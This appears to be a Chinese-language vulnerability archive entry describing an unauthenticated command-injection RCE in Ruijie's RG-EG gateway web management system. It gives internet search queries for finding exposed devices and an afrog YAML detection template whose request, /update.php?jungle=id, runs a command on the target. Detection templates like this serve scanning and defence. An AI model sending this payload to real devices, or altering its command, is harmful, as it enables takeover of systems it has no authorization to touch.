---
title: 'ruijie-rg-eg-web-mis-rce: 锐捷RG-EG易网关WEB管理系统存在RCE漏洞'
cve: ''
severity: 高危
type: ''
vendor: 锐捷
product: 锐捷RG-EG易网关WEB管理系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/ruijie-rg-eg-web-mis-rce.yaml
biupoc_url: https://poc.biu.life/ti/7Fy3xVLN4WZl1m_64JutVygGL-bBAXlWoAWyg2dmn4CPCeawLkLnUulZciabQeWSgwLWzEP_0zLgKbjYnil41XVmUOai4yxC2QfagdvP6DizuhsP37SCnHVWg23RQeHBCUZiGzvrPA
references:
- https://www.ruijie.com.cn/gy/xw-aqtg-zw/85638
- https://blog.csdn.net/qq_33608000/article/details/136713035
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-17383
- http://nic.cqrk.edu.cn/2021_04/28_09/content-22280.html
- https://claroty.com/team82/research/the-insecure-iot-cloud-strikes-again-rce-on-ruijie-cloud-connected-devices
- https://app.opencve.io/cve/?vendor=ruijie
- https://www.exploit-db.com/exploits/51727
- https://github.com/advisories/GHSA-xx25-w9gj-928r
- https://mdr.skyeye.qianxin.com/forum/share/2829
- https://www.ruijie.com.cn/gy/xw-aqtg/87328
---

# ruijie-rg-eg-web-mis-rce: 锐捷RG-EG易网关WEB管理系统存在RCE漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/7Fy3xVLN4WZl1m_64JutVygGL-bBAXlWoAWyg2dmn4CPCeawLkLnUulZciabQeWSgwLWzEP_0zLgKbjYnil41XVmUOai4yxC2QfagdvP6DizuhsP37SCnHVWg23RQeHBCUZiGzvrPA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：锐捷RG-EG易网关WEB管理系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

锐捷RG-EG易网关WEB管理系统前台RCE存在命令执行漏洞，未经身份认证的攻击者可执行任意命令控制服务器权限。Fofa: body="请输入您的RG-EG易网关的用户名和密码"Hunter: web.body="请输入您的RG-EG易网关的用户名和密码"Zoomeye: "请输入您的RG-EG易网关的用户名和密码"

## PoC

```yaml
id: ruijie-rg-eg-web-mis-rce

info:
  name: 锐捷RG-EG易网关WEB管理系统存在RCE漏洞
  author: Y3y1ng
  severity: critical
  verified: true
  description: |-
    锐捷RG-EG易网关WEB管理系统前台RCE存在命令执行漏洞，未经身份认证的攻击者可执行任意命令控制服务器权限。
    Fofa: body="请输入您的RG-EG易网关的用户名和密码"
    Hunter: web.body="请输入您的RG-EG易网关的用户名和密码"
    Zoomeye: "请输入您的RG-EG易网关的用户名和密码"
  reference:
    - https://github.com/xinyisleep/pocscan/blob/ee0c74e68ec95b82a4e4ebcdb961d6ed18a44b77/%E9%94%90%E6%8D%B7/%E9%94%90%E6%8D%B7_EG%E6%98%93%E7%BD%91%E5%85%B3_WEB%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F_%E5%89%8D%E5%8F%B0RCE.py
  tags: ruijie,rce
  created: 2023/12/10

rules:
  r0:
    request:
      method: GET
      path: /update.php?jungle=id
    expression: 'response.status == 200 && "((u|g)id|groups)=[0-9]{1,4}\\([a-z0-9]+\\)".bmatches(response.body)'
expression: r0()
```

独立文件：[`pocs/2025/2025_ruijie-rg-eg-web-mis-rce-锐捷rg-eg易网关web管理系统存在rce漏洞.yaml`](../../pocs/2025/2025_ruijie-rg-eg-web-mis-rce-锐捷rg-eg易网关web管理系统存在rce漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/ruijie-rg-eg-web-mis-rce.yaml
- https://www.ruijie.com.cn/gy/xw-aqtg-zw/85638
- https://blog.csdn.net/qq_33608000/article/details/136713035
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-17383
- http://nic.cqrk.edu.cn/2021_04/28_09/content-22280.html
- https://claroty.com/team82/research/the-insecure-iot-cloud-strikes-again-rce-on-ruijie-cloud-connected-devices
- https://app.opencve.io/cve/?vendor=ruijie
- https://www.exploit-db.com/exploits/51727
- https://github.com/advisories/GHSA-xx25-w9gj-928r
- https://mdr.skyeye.qianxin.com/forum/share/2829
- https://www.ruijie.com.cn/gy/xw-aqtg/87328
